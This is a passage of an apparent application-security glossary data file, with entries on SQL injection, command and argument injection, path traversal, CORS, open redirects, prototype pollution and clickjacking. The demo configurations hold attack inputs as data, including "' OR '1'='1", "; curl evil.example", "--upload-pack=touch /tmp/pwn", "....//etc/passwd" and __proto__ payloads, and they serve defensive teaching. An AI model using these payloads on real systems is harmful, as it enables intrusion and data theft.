      caption: "Attacker submits email = \"' OR '1'='1\" to a user lookup query. Compare string interpolation against a bound prepared statement.",
      leftTable: {
        name: "users",
        columns: ["id", "email", "role", "mfa_enabled"],
        rows: [
          [1, "admin@acme.test", "superadmin", "true"],
          [2, "alice@acme.test", "member", "true"],
          [3, "bob@acme.test", "member", "false"]
        ]
      },
      modes: [
        {
          id: "string-concat",
          label: "String interpolation (SQLi)",
          sqlSnippet: "-- Rendered SQL after interpolating input:\nSELECT id, email, role FROM users\nWHERE email = '' OR '1'='1';",
          outputColumns: ["id", "email", "role"],
          outputRows: [
            [1, "admin@acme.test", "superadmin"],
            [2, "alice@acme.test", "member"],
            [3, "bob@acme.test", "member"]
          ],
          status: "error",
          metricReadout: { label: "Rows returned", value: "3 (full table dump / admin bypass)", delta: "AST hijacked" },
          highlightRows: [0, 1, 2]
        },
        {
          id: "bound-param",
          label: "Parameterized query ($1)",
          sqlSnippet: "-- Query structure compiled before binding:\nSELECT id, email, role FROM users\nWHERE email = $1;\n-- $1 = \"' OR '1'='1\" (literal string)",
          outputColumns: ["id", "email", "role"],
          outputRows: [],
          status: "ok",
          metricReadout: { label: "Rows returned", value: "0 (no matching email)", delta: "AST intact" }
        }
      ]
    }
  },
  {
    slug: "command-injection-argv-isolation",
    term: "OS command injection",
    aka: ["shell injection", "argv array execution", "argument injection"],
    domain: "security-appsec",
    short: "Execute binaries directly with an argv array and shell=false, using -- where supported to end option parsing.",
    definition: "OS command injection occurs when untrusted input is interpolated into a shell command string passed to /bin/sh, system(), exec(), or subprocess(..., shell=True), letting metacharacters such as ;, |, &&, or $() execute arbitrary programs. Calling the OS execve family directly with an explicit argv array and shell=false removes shell parsing entirely so input stays a single argument. Even without a shell, argument injection remains possible if user text starts with a hyphen and is interpreted as a dangerous CLI flag, so validate positional inputs against a strict allowlist and use the program's documented syntax for passing them as data.",
    voiceLineage: {
      primaryVoice: "OWASP · Injection Prevention",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows OWASP's command-injection guidance prioritizing native libraries first, shell-free argv arrays second, and explicit flag termination."
    },
    typicalValues: [
      "Prefer in-process language libraries over spawning subprocesses whenever available (e.g., sharp/Pillow over shelling out to convert).",
      "Zero shell=True / child_process.exec / os.system calls with dynamic inputs; enforce execFile / spawn with shell: false.",
      "Insert '--' before untrusted positional inputs where it ends option parsing, and allowlist permitted subcommands."
    ],
    implementationNotes: [
      "Use Node's execFile/spawn (with default shell: false), Python's subprocess.run([...], shell=False), or Go's exec.Command(bin, args...) with absolute binary paths.",
      "Check how the program parses filenames and patterns. Use '--' where supported. For GNU find, prefix relative starting paths with './'.",
      "Validate inputs against tight allowlists (for example /^[a-zA-Z0-9._-]+$/) and enforce strict timeouts, memory caps, and minimal sanitized env maps.",
      "Run unavoidable external converters (PDF, FFmpeg, ImageMagick) inside a non-root, network-isolated container or microVM sandbox."
    ],
    antiPatterns: [
      "Calling child_process.exec(`git log ${branch}`) or subprocess.run(f'ffmpeg -i {file}', shell=True) with user-controlled strings.",
      "Trying to block shell injection with a blocklist of ; and | while missing backticks, newlines, or $() command substitution.",
      "Passing untrusted values to execFile where the program can parse them as flags (e.g., curl -o or git --upload-pack).",
      "Inheriting the full parent process.env containing database passwords and cloud tokens into an untrusted child process."
    ],
    triggerPhrases: [
      "prevent command injection in subprocess",
      "execFile vs exec shell false",
      "argument injection hyphen flag bypass",
      "user input passed to ffmpeg or imagemagick",
      "shell metacharacters rce vulnerability",
      "python subprocess shell true security risk"
    ],
    companionTerms: ["parameterized-queries-sql-injection", "path-traversal-canonical-root"],
    relatedTerms: ["container-least-privilege-non-root", "llm-output-sink-sanitization", "sandbox-filesystem-network-egress", "tool-parameter-semantic-constraints", "insecure-deserialization"],
    promptRule: "Prefer native libraries; when spawning processes, use shell=false with an explicit argv array, keep untrusted inputs from being parsed as flags ('--' where supported), and strip inherited secrets from env.",
    promptAvoid: "shell=True, child_process.exec with interpolated strings, regex metacharacter blocklists, and unprotected flag positions.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "Process-execution contract for invoking a CLI media/git helper with user-supplied arguments.",
      baselineSchema: [
        { field: "invocation", type: "enum", required: true, constraint: "execFile / spawn argv array" },
        { field: "shell", type: "boolean", required: true, constraint: "false (no /bin/sh parsing)" },
        { field: "optionTerminator", type: "string", required: true, constraint: "'--' where supported or the program's documented alternative" },
        { field: "envPolicy", type: "enum", required: true, constraint: "minimal allowlisted env (no secrets)" }
      ],
      mutations: [
        {
          id: "argv-hardened",
          label: "execFile('/usr/bin/rg', ['--fixed-strings', '--', query, dir], { shell: false, env: {} })",
          diffSummary: "Direct execve + flag terminator + scrubbed env",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "Shell metacharacters and leading hyphens are passed as literal search text, never executed or parsed as flags."
        },
        {
          id: "shell-interp",
          label: "exec(`rg ${query} ${dir}`) via /bin/sh",
          diffSummary: "~ shell: true with interpolated string",
          severity: "breaking",
          failingChecks: ["$(id) or ; curl evil.example executes arbitrary shell commands", "inherits full process.env secrets"],
          downstreamImpact: "Immediate remote code execution (RCE) under the application service user."
        },
        {
          id: "missing-terminator",
          label: "execFile('git', ['ls-remote', userUrl], { shell: false }) without '--'",
          diffSummary: "~ optionTerminator: omitted",
          severity: "breaking",
          failingChecks: ["userUrl='--upload-pack=touch /tmp/pwn' parsed as CLI option"],
          downstreamImpact: "Argument injection executes attacker-chosen binary options even though shell=false blocked metacharacters."
        }
      ]
    }
  },
  {
    slug: "path-traversal-canonical-root",
    term: "Path traversal",
    aka: ["directory traversal", "dot-dot-slash attack", "zip slip", "canonical path containment"],
    domain: "security-appsec",
    short: "Resolve the canonical path with symlinks expanded and verify it stays strictly inside the base directory.",
    definition: "Path traversal (dot-dot-slash) lets an attacker escape an intended file root using sequences such as ../, URL-encoded equivalents, backslashes, or symlinks inside uploaded archives (Zip Slip) to read secrets or overwrite application files. String replacements that strip '../' once are trivially bypassed by nested sequences like '....//' or symlinks pointing outside the root. Safe file handling avoids user-controlled paths altogether by indexing files by generated UUIDs, and when path lookup is required, resolves the real canonical path and verifies it starts with the canonical base directory plus a trailing path separator.",
    voiceLineage: {
      primaryVoice: "OWASP · File & Path Security",
      voiceId: "owasp-security-engineering",
      traditionNote: "Draws on OWASP path-traversal and Zip Slip defenses emphasizing OS-level canonicalization and opaque storage keys over string sanitization."
    },
    typicalValues: [
      "Map uploaded files to server-generated UUIDv4 keys on disk/object storage; store the original filename as metadata only.",
      "Always append path.sep to the canonical baseDir before startsWith() so '/srv/uploads_secret' cannot match '/srv/uploads'.",
      "Check every archive member's canonical destination path and reject symlinks or hard links before extracting."
    ],
    implementationNotes: [
      "Prefer opaque database IDs mapped to internal paths rather than accepting client-supplied filenames or relative directories.",
      "Canonicalize both the base root and target path via fs.realpath / os.path.realpath (resolving symlinks and .. segments) and check target.startsWith(baseRoot + path.sep).",
      "Reject null bytes, drive prefixes, absolute paths, and symlink entries during tar/zip extraction to prevent Zip Slip.",
      "For symlink races on Linux, use openat2() relative to a trusted root descriptor with RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS."
    ],
    antiPatterns: [
      "Doing filename.replace('../', '') once, which collapses '....//' directly into '../'.",
      "Checking target.startsWith('/var/app/uploads') without a trailing slash, allowing sibling '/var/app/uploads-private' escapes.",
      "Validating the lexical path with path.resolve() without realpath(), allowing a symlink inside the directory to escape.",
      "Extracting user-uploaded zip or tar archives directly to disk without validating each entry's resolved destination."
    ],
    triggerPhrases: [
      "dot dot slash path traversal vulnerability",
      "zip slip archive extraction escape",
      "file download endpoint reads etc passwd",
      "path.join does not prevent directory traversal",
      "symlink escape outside upload root",
      "canonicalize path and verify base directory"
    ],
    companionTerms: ["command-injection-argv-isolation", "open-redirect-allowlist-validation"],
    relatedTerms: ["container-least-privilege-non-root", "parameterized-queries-sql-injection", "request-body-size-streaming-limits", "sandbox-filesystem-network-egress"],
    promptRule: "Use server-generated opaque keys for stored files; when paths are unavoidable, canonicalize with realpath, verify a trailing-separator root prefix, and block symlinks in archives.",
    promptAvoid: "string-replacing '../', startsWith() without a trailing separator, or extracting archives without per-entry boundary checks.",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "File download handler receiving ?file=....//....//etc/passwd or a symlinked archive entry inside /srv/uploads.",
      nodes: [
        { id: "input", label: "Untrusted path / zip entry", layer: "Request" },
        { id: "join", label: "path.resolve(root, name)", layer: "Lexical" },
        { id: "real", label: "fs.realpath (expand symlinks)", layer: "OS" },
        { id: "prefix", label: "startsWith(root + sep)", layer: "Guard" },
        { id: "read", label: "openat2() beneath root, no symlinks", layer: "Filesystem" }
      ],
      edges: [
        { from: "input", to: "join" },
        { from: "join", to: "real" },
        { from: "real", to: "prefix" },
        { from: "prefix", to: "read" }
      ],
      scenarios: [
        {
          id: "naive-replace",
          label: "Single replace('../', '') only",
          nodeStates: { input: "healthy", join: "degraded", real: "skipped", prefix: "skipped", read: "failed" },
          summaryMetric: { label: "Resolved target", value: "/srv/..../etc/passwd (escaped root)" },
          explanation: "A single replace turns the first '....//' into '../' and leaves the second intact. The path escapes /srv/uploads even if the file doesn't exist."
        },
        {
          id: "canonical-guard",
          label: "realpath + trailing-sep prefix + constrained openat2()",
          nodeStates: { input: "healthy", join: "healthy", real: "healthy", prefix: "healthy", read: "skipped" },
          summaryMetric: { label: "Resolved target", value: "Rejected (outside root or not found)" },
          explanation: "Canonicalization resolves both traversal segments and symlinks, and the trailing-separator prefix check rejects any path outside /srv/uploads/."
        }
      ]
    }
  },
  {
    slug: "cors-preflight-origin-allowlist",
    term: "CORS preflight & strict origin allowlists",
    aka: ["CORS misconfiguration", "Access-Control-Allow-Origin", "CORS preflight", "origin reflection vulnerability"],
    domain: "security-appsec",
    short: "Validate Origin against an exact allowlist before enabling credentials; never reflect arbitrary origins or null.",
    definition: "Cross-Origin Resource Sharing (CORS) relaxes the browser's Same-Origin Policy so trusted web origins can read responses from an API. When an API blindly reflects the incoming Origin header or allows 'null' alongside Access-Control-Allow-Credentials: true, any malicious site can issue credentialed fetch calls and read private user responses straight out of the victim's browser. Safe CORS checks the incoming Origin against an exact scheme+host+port allowlist, sets Vary: Origin so CDNs do not poison responses across origins, and keeps credentials disabled on public wildcard endpoints.",
    voiceLineage: {
      primaryVoice: "OWASP · Browser Security Model",
      voiceId: "owasp-security-engineering",
      traditionNote: "Grounded in browser Same-Origin Policy security engineering where permissive CORS reflection turns authenticated APIs into cross-origin data leaks."
    },
    typicalValues: [
      "Exact origin match set (e.g., https://app.example.com) — never substring, prefix, or unanchored regex matching.",
      "Always emit Vary: Origin whenever Access-Control-Allow-Origin varies dynamically by request.",
      "Cache preflight OPTIONS via Access-Control-Max-Age (e.g., 600–7200 s) while keeping Allow-Methods and Allow-Headers minimal."
    ],
    implementationNotes: [
      "Compare req.headers.origin against an exact Set of allowed origins (scheme + host + port) before emitting Access-Control-Allow-Origin.",
      "Never allow Origin: null on credentialed endpoints, because sandboxed iframes and local files can forge null origins.",
      "Remember that CORS is a browser response-read control, not a server-side firewall — non-browser clients ignore it, and simple requests still execute without preflight.",
      "Include Vary: Origin on dynamic CORS responses so shared proxies and CDNs do not serve Origin A's ACAO header to Origin B."
    ],
    antiPatterns: [
      "Reflecting req.headers.origin verbatim with Access-Control-Allow-Credentials: true to bypass the browser's '*' + credentials restriction.",
      "Validating origin with origin.endsWith('example.com') or origin.startsWith('https://app.example.com'), which matches evil-example.com or app.example.com.attacker.net.",
      "Allowing Origin: null with credentials enabled.",
      "Relying on CORS alone as CSRF protection while accepting simple POST requests without origin/token checks."
    ],
    triggerPhrases: [
      "cors reflecting origin with credentials true",
      "access control allow origin null vulnerability",
      "cors wildcard with credentials error",
      "regex bypass on cors origin allowlist",
      "cdn caching wrong access control allow origin",
      "does cors prevent csrf attacks"
    ],
    companionTerms: ["csrf-samesite-origin-checks", "security-headers-defense-in-depth"],
    relatedTerms: ["clickjacking-frame-ancestors-csp", "open-redirect-allowlist-validation", "session-fixation-cookie-flags", "xss-csp-trusted-types-sanitization"],
    promptRule: "Match Origin against an exact Set of allowed scheme+host+port values, forbid null on credentialed routes, emit Vary: Origin, and never reflect arbitrary origins.",
    promptAvoid: "verbatim Origin reflection, startsWith/endsWith host checks, allowing Origin: null, or treating CORS as CSRF protection.",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "How four incoming Origin values behave on a credentialed API under naive reflection/suffix checks versus an exact origin allowlist.",
      rowLabels: ["https://app.example.com", "https://app.example.com.evil.net", "https://notexample.com", "null (sandboxed iframe)"],
      colLabels: ["ACAO Emitted", "Credentials Allowed", "Cross-Origin Read"],
      colorScale: "status",
      modes: [
        {
          id: "naive-reflect",
          label: "Naive reflection / suffix match",
          cells: [
            [
              { value: 1, display: "Allowed", detail: "Legitimate frontend origin matches.", state: "active" },
              { value: 1, display: "true", detail: "Cookies sent for legitimate app.", state: "active" },
              { value: 1, display: "Expected", detail: "Intended first-party access.", state: "active" }
            ],
            [
              { value: 0, display: "Reflected", detail: "startsWith('https://app.example.com') falsely matches attacker domain.", state: "warn" },
              { value: 0, display: "true", detail: "Victim cookies attached to attacker fetch.", state: "warn" },
              { value: 0, display: "LEAKED", detail: "Attacker JS reads private JSON response.", state: "warn" }
            ],
            [
              { value: 0, display: "Reflected", detail: "endsWith('example.com') falsely matches notexample.com.", state: "warn" },
              { value: 0, display: "true", detail: "Victim cookies attached.", state: "warn" },
              { value: 0, display: "LEAKED", detail: "Attacker reads authenticated account data.", state: "warn" }
            ],
            [
              { value: 0, display: "null", detail: "Origin: null whitelisted for local dev leaks to prod.", state: "warn" },
              { value: 0, display: "true", detail: "Sandboxed iframe sends credentialed request.", state: "warn" },
              { value: 0, display: "LEAKED", detail: "Sandboxed iframe exfiltrates API response.", state: "warn" }
            ]
          ],
          summaryReadout: { label: "Unauthorized origins able to read API", value: "3 of 3 attacker origins" }
        },
        {
          id: "strict-allowlist",
          label: "Exact Set allowlist + Vary: Origin",
          cells: [
            [
              { value: 1, display: "Exact match", detail: "Present in ALLOWED_ORIGINS Set; Vary: Origin emitted.", state: "active" },
              { value: 1, display: "true", detail: "Credentialed read allowed for exact origin only.", state: "active" },
              { value: 1, display: "Expected", detail: "First-party frontend works cleanly.", state: "active" }
            ],
            [
              { value: 1, display: "Omitted", detail: "Not in exact Set; no ACAO header emitted.", state: "pruned" },
              { value: 1, display: "Blocked", detail: "Browser blocks JS from reading response.", state: "pruned" },
              { value: 1, display: "Denied", detail: "Cross-origin read prevented by browser SOP.", state: "active" }
            ],
            [
              { value: 1, display: "Omitted", detail: "Exact equality rejects lookalike suffix domain.", state: "pruned" },
              { value: 1, display: "Blocked", detail: "No ACAO header emitted.", state: "pruned" },
              { value: 1, display: "Denied", detail: "Attacker cannot read response.", state: "active" }
            ],
            [
              { value: 1, display: "Omitted", detail: "null origin explicitly rejected.", state: "pruned" },
              { value: 1, display: "Blocked", detail: "Sandboxed iframe blocked from reading response.", state: "pruned" },
              { value: 1, display: "Denied", detail: "Zero cross-origin data exposure.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Unauthorized origins able to read API", value: "0 (all blocked)" }
        }
      ]
    }
  },
  {
    slug: "open-redirect-allowlist-validation",
    term: "Open redirect",
    aka: ["unvalidated redirect", "returnUrl hijacking", "OAuth redirect_uri abuse"],
    domain: "security-appsec",
    short: "Restrict login and callback redirects to relative paths or an exact host allowlist parsed with a URL parser.",
    definition: "An open redirect occurs when an application redirects users to a client-supplied URL parameter such as next, returnTo, or redirect_uri without strictly validating the destination. Attackers abuse trusted brand domains in phishing links and chain open redirects with OAuth authorization flows to steal authorization codes or tokens via Referer headers and permissive redirect_uri matching. Robust validation either maps opaque server-side destination IDs or parses the target with a standard URL parser, requiring a safe relative path (single leading slash, no backslash or protocol-relative //) or an exact scheme and origin allowlist match.",
    voiceLineage: {
      primaryVoice: "OWASP · Redirect & Phishing Defense",
      voiceId: "owasp-security-engineering",
      traditionNote: "Reflects OWASP unvalidated-redirect guidance emphasizing strict URL parser canonicalization over fragile prefix checks."
    },
    typicalValues: [
      "Prefer relative path redirects starting with '/' where the second character is neither '/' nor '\\' and URL parsing confirms same origin.",
      "For cross-origin SSO/OAuth callbacks, require exact string match on full registered redirect_uri (no prefix or wildcard matching).",
      "Fallback to a safe default route such as '/dashboard' whenever validation fails."
    ],
    implementationNotes: [
      "Parse candidate URLs with `new URL(candidate, 'https://app.example.com')` and verify `parsed.origin === 'https://app.example.com'` plus `candidate.startsWith('/') && !candidate.startsWith('//')` and no backslashes.",
      "Reject non-HTTP(S) schemes such as javascript:, data:, or blob: before rendering links or issuing redirects.",
      "On OAuth 2.0 / OIDC authorization servers, compare redirect_uri by exact byte equality against pre-registered URIs rather than domain wildcards.",
      "Strip control characters and whitespace before parsing because browsers normalize tabs, newlines, and backslashes inconsistently."
    ],
    antiPatterns: [
      "Checking `next.startsWith('/')` alone, which passes protocol-relative URLs like `//evil.example` and `/\\evil.example`.",
      "Checking `next.includes('app.example.com')` or `startsWith('https://app.example.com')`, bypassed by `https://app.example.com@evil.example` or `https://app.example.com.evil.example`.",
      "Allowing wildcard OAuth redirect_uri patterns like `https://*.example.com/*`, letting any subdomain open redirect steal auth codes.",
      "Passing unvalidated redirect parameters directly into `window.location.href`, enabling `javascript:` XSS."
    ],
    triggerPhrases: [
      "open redirect in returnUrl login parameter",
      "protocol relative double slash redirect bypass",
      "validate next redirect url safely",
      "oauth redirect_uri open redirect token theft",
      "startswith slash bypassed by evil domain",
      "phishing link abusing trusted domain redirect"
    ],
    companionTerms: ["csrf-samesite-origin-checks", "path-traversal-canonical-root"],
    relatedTerms: ["oauth2-pkce-token-rotation", "cors-preflight-origin-allowlist", "passkeys-webauthn-phishing-resistance", "ssrf-egress-allowlist-defense"],
    promptRule: "Validate redirect targets with a standard URL parser against same-origin relative paths (rejecting // and backslashes) or an exact allowlist, defaulting safely on failure.",
    promptAvoid: "startsWith('/') checks alone, substring host matching, wildcard OAuth redirect_uris, and allowing javascript: schemes.",
    demoConfig: {
      archetype: "eval-rubric-grader",
      caption: "Evaluating tricky returnUrl redirect payloads: naive string prefix check (judge) versus strict URL-parser origin validation (human oracle).",
      cases: [
        {
          id: "proto-relative",
          prompt: "GET /login?next=//evil.example/phish",
          outputExcerpt: "Naive check: next.startsWith('/') -> ALLOWED (redirects browser to https://evil.example/phish)",
          rubricChecks: [
            { criterion: "Blocks protocol-relative // host redirect", humanPass: false, judgePass: true, failureMode: "startsWith('/') passes //evil.example" },
            { criterion: "Enforces parsed same-origin match", humanPass: false, judgePass: true, failureMode: "no URL parser origin verification" }
          ]
        },
        {
          id: "userinfo-bypass",
          prompt: "GET /login?next=https://app.example.com@evil.example/steal",
          outputExcerpt: "Naive check: startsWith('https://app.example.com') -> ALLOWED (browser treats app.example.com as URL username)",
          rubricChecks: [
            { criterion: "Rejects URL userinfo (@) host spoofing", humanPass: false, judgePass: true, failureMode: "prefix check ignores @ host delimiter" },
            { criterion: "Extracts canonical hostname via URL parser", humanPass: false, judgePass: true, failureMode: "hostname is evil.example, not app.example.com" }
          ]
        },
        {
          id: "backslash-norm",
          prompt: "GET /login?next=/\\evil.example",
          outputExcerpt: "Naive check: startsWith('/') && !startsWith('//') -> ALLOWED (WHATWG URL normalizes \\ to /)",
          rubricChecks: [
            { criterion: "Rejects backslash-to-slash browser normalization", humanPass: false, judgePass: true, failureMode: "browsers rewrite /\\evil.example to //evil.example" }
          ]
        },
        {
          id: "safe-relative",
          prompt: "GET /login?next=/settings/billing?tab=invoices",
          outputExcerpt: "Strict check: parsed.origin === 'https://app.example.com' and single leading '/' -> ALLOWED",
          rubricChecks: [
            { criterion: "Allows valid same-origin relative path", humanPass: true, judgePass: true },
            { criterion: "Preserves safe query string without external host", humanPass: true, judgePass: true }
          ]
        }
      ],
      strictModeToggleLabel: "Strict URL-parser origin check (zero naive bypasses)"
    }
  },
  {
    slug: "prototype-pollution-null-prototype",
    term: "Prototype pollution",
    aka: ["__proto__ injection", "constructor.prototype pollution", "Object.create(null)"],
    domain: "security-appsec",
    short: "Block __proto__/constructor keys in recursive merges and use Map or null-prototype objects for untrusted keys.",
    definition: "Prototype pollution is a JavaScript-specific vulnerability in which untrusted input injects properties onto Object.prototype via keys like __proto__, constructor, or prototype during recursive object merges, path setters, or query-string parsing. Once Object.prototype is mutated, every plain object in the runtime inherits the attacker's property, flipping authorization defaults (e.g., isAdmin), injecting template options, or triggering server-side RCE via child_process env gadgets. Defense validates payloads against strict schemas that strip unknown keys, blocks prototype keys in merge utilities, and uses Map or Object.create(null) for arbitrary user-keyed dictionaries.",
    voiceLineage: {
      primaryVoice: "OWASP · JavaScript & Runtime Security",
      voiceId: "owasp-security-engineering",
      traditionNote: "Captures JavaScript ecosystem AppSec lessons where dynamic prototype chains turn innocent recursive merge helpers into global privilege or RCE gadgets."
    },
    typicalValues: [
      "Explicit forbidden-key blocklist on every dynamic property write: __proto__, constructor, prototype.",
      "Prefer ES6 Map or Object.create(null) whenever dictionary keys come from user input.",
      "Run Node with --disable-proto=delete (or throw) in hardened services when legacy libraries permit."
    ],
    implementationNotes: [
      "Validate and strip request bodies at the boundary with strict schemas (Zod strictObject / JSON Schema additionalProperties: false) before merging into state.",
      "Use `Object.hasOwn(obj, key)` instead of `key in obj` when checking dictionary membership on plain objects.",
      "Guard recursive merge and dotted-path setter helpers by rejecting `__proto__`, `constructor`, and `prototype` at every path segment.",
      "Audit dependencies (lodash, qs, merge, deep-extend) via lockfile vulnerability scanning and avoid writing custom deep-merge utilities."
    ],
    antiPatterns: [
      "Writing a recursive `merge(target, req.body)` helper that assigns `target[key] = source[key]` without blocking `__proto__` or `constructor`.",
      "Using plain `{}` objects as user-keyed caches or counters and checking `if (cache[userKey])` without `Object.hasOwn`.",
      "Blocking only `__proto__` while forgetting `{\"constructor\": {\"prototype\": {\"isAdmin\": true}}}`.",
      "Passing unvalidated req.body directly into template engine options or `child_process` options objects."
    ],
    triggerPhrases: [
      "javascript prototype pollution vulnerability",
      "__proto__ injection in deep merge",
      "constructor prototype payload node rce",
      "object create null vs plain object dictionary",
      "prevent prototype pollution in express api",
      "zod strip unknown keys prototype safety"
    ],
    companionTerms: ["parameterized-queries-sql-injection", "llm-output-sink-sanitization"],
    relatedTerms: ["sbom-dependency-pinning-lockfiles", "xss-csp-trusted-types-sanitization", "command-injection-argv-isolation", "tool-calling-schema", "insecure-deserialization"],
    promptRule: "Parse untrusted JSON with strict schemas that strip unknown keys, reject __proto__/constructor/prototype in any dynamic merge, and use Map or Object.create(null) for user-keyed maps.",
    promptAvoid: "unguarded recursive object merges, plain-object dictionaries indexed by user strings, and blocking only __proto__ without constructor.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "JSON merge contract for PATCH /profile evaluating safe updates against __proto__ and constructor.prototype pollution payloads.",
      baselineSchema: [
        { field: "displayName", type: "string", required: false, constraint: "max 80 chars" },
        { field: "theme", type: "enum", required: false, constraint: "'light' | 'dark'" },
        { field: "unknownKeys", type: "policy", required: true, constraint: "stripped / rejected (additionalProperties: false)" },
        { field: "dictionaryBacking", type: "runtime", required: true, constraint: "Map or Object.create(null)" }
      ],
      mutations: [
        {
          id: "safe-patch",
          label: "{ \"displayName\": \"Ada\", \"theme\": \"dark\" }",
          diffSummary: "Matches strict schema; no prototype keys",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "Updates only allowlisted profile fields; Object.prototype remains untouched."
        },
        {
          id: "proto-key",
          label: "{ \"__proto__\": { \"isAdmin\": true } }",
          diffSummary: "~ attempts write to Object.prototype.isAdmin",
          severity: "breaking",
          failingChecks: ["forbidden prototype key '__proto__'", "unknown key rejected by strict schema"],
          downstreamImpact: "In an unguarded deep merge, every user object lacking an own isAdmin property suddenly evaluates user.isAdmin === true."
        },
        {
          id: "constructor-proto",
          label: "{ \"constructor\": { \"prototype\": { \"shell\": \"/bin/sh\" } } }",
          diffSummary: "~ bypasses __proto__-only filter via constructor.prototype",
          severity: "breaking",
          failingChecks: ["forbidden key 'constructor' / 'prototype'", "child_process options gadget risk"],
          downstreamImpact: "Pollutes default spawn options across the Node process, turning downstream helper calls into RCE."
        }
      ]
    }
  },
  {
    slug: "clickjacking-frame-ancestors-csp",
    term: "Clickjacking",
    aka: ["UI redressing", "frame-ancestors", "X-Frame-Options"],
    domain: "security-appsec",
    short: "Stop invisible iframe click hijacking with CSP frame-ancestors (and X-Frame-Options: DENY fallback).",
    definition: "Clickjacking (UI redressing) loads a target application inside a transparent or disguised iframe beneath a decoy page so a user's innocent click actually presses an authenticated button such as Approve, Transfer, or Grant OAuth Access. Modern defense uses the Content-Security-Policy `frame-ancestors` directive — `'none'` by default, or `'self'` plus an explicit origin allowlist for intentional embeds — which checks the entire ancestor chain, unlike the obsolete single-hop X-Frame-Options header. Sending `X-Frame-Options: DENY` alongside `frame-ancestors 'none'` maintains coverage for legacy browsers without weakening modern enforcement.",
    voiceLineage: {
      primaryVoice: "OWASP · Browser Defense in Depth",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows OWASP's clickjacking defense standard replacing fragile JavaScript frame-busters with declarative browser-enforced CSP framing policies."
    },
    typicalValues: [
      "Default for all authenticated pages: Content-Security-Policy: frame-ancestors 'none'; plus X-Frame-Options: DENY.",
      "For intentional widget embeds: scope frame-ancestors to explicit HTTPS origins on only the embeddable route, never site-wide.",
      "Pair with SameSite=Lax/Strict cookies so cross-site iframes cannot even attach session cookies."
    ],
    implementationNotes: [
      "Emit `frame-ancestors` as an HTTP response header (not a `<meta>` CSP tag, which browsers ignore for framing directives).",
      "Apply `frame-ancestors 'none'` globally at the reverse proxy or middleware layer, then override only for explicitly designed embed endpoints.",
      "Do not rely on deprecated `X-Frame-Options: ALLOW-FROM`, which modern browsers ignore.",
      "Add step-up confirmation or WebAuthn re-authentication on destructive actions if a page must ever be embedded cross-origin."
    ],
    antiPatterns: [
      "Using JavaScript frame-busting (`if (top !== self) top.location = ...`), trivially defeated by `<iframe sandbox='allow-forms allow-scripts'>`.",
      "Setting `frame-ancestors` inside an HTML `<meta http-equiv='Content-Security-Policy'>` tag where browsers silently ignore it.",
      "Disabling framing protection globally across the whole app because one marketing widget needs to be embedded.",
      "Relying on `X-Frame-Options: ALLOW-FROM https://partner.example` in modern Chrome, Firefox, or Safari."
    ],
    triggerPhrases: [
      "prevent clickjacking iframe overlay attack",
      "csp frame-ancestors vs x-frame-options",
      "meta tag frame-ancestors ignored by browser",
      "safely allow partner site to iframe embed widget",
      "javascript frame buster bypassed by sandbox",
      "ui redressing on oauth consent screen"
    ],
    companionTerms: ["security-headers-defense-in-depth", "csrf-samesite-origin-checks"],
    relatedTerms: ["cors-preflight-origin-allowlist", "xss-csp-trusted-types-sanitization", "session-fixation-cookie-flags", "open-redirect-allowlist-validation"],
    promptRule: "Send Content-Security-Policy: frame-ancestors 'none' as an HTTP header (with X-Frame-Options: DENY), and relax framing only on dedicated embed routes with explicit origins.",
    promptAvoid: "JS frame-busters, <meta> frame-ancestors tags, deprecated X-Frame-Options ALLOW-FROM, or global framing opt-outs.",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "Framing outcomes across four embed contexts when comparing legacy/missing controls against HTTP CSP frame-ancestors.",
      rowLabels: ["Attacker transparent iframe", "Nested A -> B -> App chain", "Sandboxed iframe (no top-nav)", "Authorized partner embed route"],
      colLabels: ["Frame Blocked", "Ancestor Chain Checked", "Bypass Resistant"],
      colorScale: "status",
      modes: [
        {
          id: "legacy-buster",
          label: "JS frame-buster / <meta> CSP",
          cells: [
            [
              { value: 0, display: "Bypassed", detail: "<meta> frame-ancestors is ignored by browsers.", state: "warn" },
              { value: 0, display: "No", detail: "Only top-level check attempted in JS.", state: "warn" },
              { value: 0, display: "Fails", detail: "Attacker traps clicks on hidden buttons.", state: "warn" }
            ],
            [
              { value: 0, display: "Bypassed", detail: "Nested iframe chain slips past single-hop checks.", state: "warn" },
              { value: 0, display: "No", detail: "Grandparent origin not validated.", state: "warn" },
              { value: 0, display: "Fails", detail: "Double-framing clickjacking succeeds.", state: "warn" }
            ],
            [
              { value: 0, display: "Bypassed", detail: "sandbox attribute blocks top.location navigation.", state: "warn" },
              { value: 0, display: "No", detail: "JS buster throws SecurityError and stays framed.", state: "warn" },
              { value: 0, display: "Fails", detail: "Classic frame-buster defeat.", state: "warn" }
            ],
            [
              { value: 1, display: "Allowed", detail: "Embed loads, but every other route is exposed too.", state: "active" },
              { value: 0, display: "No", detail: "No origin allowlist enforced.", state: "warn" },
              { value: 0, display: "Fails", detail: "Over-broad exposure across app.", state: "warn" }
            ]
          ],
          summaryReadout: { label: "Clickjacking resistance", value: "Broken (bypassable in modern browsers)" }
        },
        {
          id: "csp-header",
          label: "HTTP CSP frame-ancestors + XFO: DENY",
          cells: [
            [
              { value: 1, display: "Blocked", detail: "Browser refuses to render iframe for frame-ancestors 'none'.", state: "active" },
              { value: 1, display: "Yes", detail: "Enforced natively before document paint.", state: "active" },
              { value: 1, display: "Strong", detail: "Independent of JavaScript execution.", state: "active" }
            ],
            [
              { value: 1, display: "Blocked", detail: "Every ancestor in the chain must satisfy frame-ancestors.", state: "active" },
              { value: 1, display: "Yes", detail: "Stops double-framing through allowed intermediaries.", state: "active" },
              { value: 1, display: "Strong", detail: "Full chain validated by browser.", state: "active" }
            ],
            [
              { value: 1, display: "Blocked", detail: "Iframe sandbox cannot override HTTP CSP header.", state: "active" },
              { value: 1, display: "Yes", detail: "Enforced at navigation layer.", state: "active" },
              { value: 1, display: "Strong", detail: "Zero client-side bypass.", state: "active" }
            ],
            [
              { value: 1, display: "Scoped", detail: "Dedicated /embed route sets explicit https://partner.example.", state: "active" },
